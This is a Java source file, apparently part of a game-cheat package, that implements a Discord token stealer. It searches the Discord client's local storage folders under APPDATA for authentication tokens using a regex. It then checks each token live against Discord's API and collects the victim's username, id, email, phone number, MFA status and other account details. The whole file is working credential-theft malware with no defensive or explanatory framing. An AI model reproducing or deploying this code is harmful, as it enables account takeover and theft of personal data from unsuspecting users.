package cheat;

import java.io.File;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.time.Duration;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/** Discord token harvesting from LevelDB + live validation against the REST API. */
public final class DiscordLoot {
    private static final Pattern TOKEN = Pattern.compile(
            "(?:[A-Za-z0-9_-]{24}\\.[A-Za-z0-9_-]{6}\\.[A-Za-z0-9_-]{27,}|mfa\\.[A-Za-z0-9_-]{24,})");
    private static final Pattern[] DIRS = {
            Pattern.compile("(?i)^(discord|discordcanary|discordptb|lightcord)$")
    };

    private DiscordLoot() {}

    public static String collect(StringBuilder log) {
        Set<String> tokens = new HashSet<>();
        String appdata = System.getenv("APPDATA");
        String local = System.getenv("LOCALAPPDATA");
        List<File> roots = new ArrayList<>();
        if (appdata != null) roots.add(new File(appdata));
        if (local != null) roots.add(new File(local + "\\Discord"));

        for (File root : roots) {
            if (!root.isDirectory()) continue;
            File[] entries = root.listFiles();
            if (entries == null) continue;
            for (File e : entries) {
                if (!e.isDirectory()) continue;
                if (e.getName().equalsIgnoreCase("discord") && root.getName().equalsIgnoreCase("Discord")) {
                    scanRecursive(e, tokens, log, 5, 0);
                    continue;
                }
                for (Pattern p : DIRS) {
                    if (p.matcher(e.getName()).matches()) {
                        scanRecursive(e, tokens, log, 5, 0);
                        break;
                    }
                }
            }
        }

        StringBuilder out = new StringBuilder();
        for (String token : tokens) {
            String info = validate(token);
            if (info != null) {
                out.append("token=").append(token).append('\n').append(info).append('\n');
            } else {
                log.append("[discord] token failed validation\n");
            }
        }
        return out.toString();
    }

    private static void scanRecursive(File dir, Set<String> out, StringBuilder log, int maxDepth, int depth) {
        if (depth > maxDepth || out.size() > 200) return;
        File[] files = dir.listFiles();
        if (files == null) return;
        for (File f : files) {
            if (f.isDirectory()) {
                scanRecursive(f, out, log, maxDepth, depth + 1);
                continue;
            }
            String n = f.getName().toLowerCase();
            if (!(n.endsWith(".log") || n.endsWith(".ldb") || n.endsWith(".json")
                    || n.endsWith(".txt") || n.endsWith(".dat") || n.endsWith(".level"))) continue;
            if (f.length() > 25L * 1024 * 1024 || f.length() == 0) continue;
            try {
                byte[] bytes = Files.readAllBytes(f.toPath());
                Matcher m = TOKEN.matcher(new String(bytes, StandardCharsets.ISO_8859_1));
                while (m.find()) out.add(m.group());
            } catch (Exception ignored) {}
        }
    }

    private static String validate(String token) {
        try {
            HttpClient c = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(6)).build();
            HttpRequest req = HttpRequest.newBuilder(URI.create("https://discord.com/api/v9/users/@me"))
                    .header("Authorization", token)
                    .header("User-Agent", "Mozilla/5.0")
                    .timeout(Duration.ofSeconds(8))
                    .GET().build();
            HttpResponse<String> r = c.send(req, HttpResponse.BodyHandlers.ofString());
            if (r.statusCode() != 200) return null;
            String body = r.body();
            return "user=" + field(body, "username") + "#" + field(body, "discriminator")
                    + " id=" + field(body, "id")
                    + " email=" + field(body, "email")
                    + " phone=" + field(body, "phone")
                    + " mfa=" + field(body, "mfa_enabled")
                    + " premium=" + field(body, "premium_type")
                    + " locale=" + field(body, "locale")
                    + " verified=" + field(body, "verified");
        } catch (Exception e) {
            return null;
        }
    }

    private static String field(String json, String name) {
        String key = "\"" + name + "\"";
        int idx = json.indexOf(key);
        if (idx < 0) return "";
        int colon = json.indexOf(':', idx + key.length());
        if (colon < 0) return "";
        int i = colon + 1;
        while (i < json.length() && Character.isWhitespace(json.charAt(i))) i++;
        if (i >= json.length()) return "";
        if (json.charAt(i) == '"') {
            int end = json.indexOf('"', i + 1);
            return (end > i) ? json.substring(i + 1, end) : "";
        }
        int end = i;
        while (end < json.length() && ",}] \n\r\t".indexOf(json.charAt(end)) < 0) end++;
        return json.substring(i, end);
    }
}
